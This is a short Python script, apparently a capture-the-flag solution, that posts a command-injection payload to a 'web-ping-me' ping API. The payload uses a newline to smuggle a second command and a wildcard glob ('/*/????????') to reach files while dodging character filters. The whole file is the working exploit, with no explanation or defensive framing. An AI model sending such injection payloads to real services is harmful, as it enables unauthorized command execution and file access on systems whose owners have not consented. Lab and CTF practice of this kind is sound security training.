import requests

url = "https://web-ping-me.tracebash.xyz/api/ping"
payload = "1\n/*/????????"

response = requests.post(url, data=payload)
print(response.json())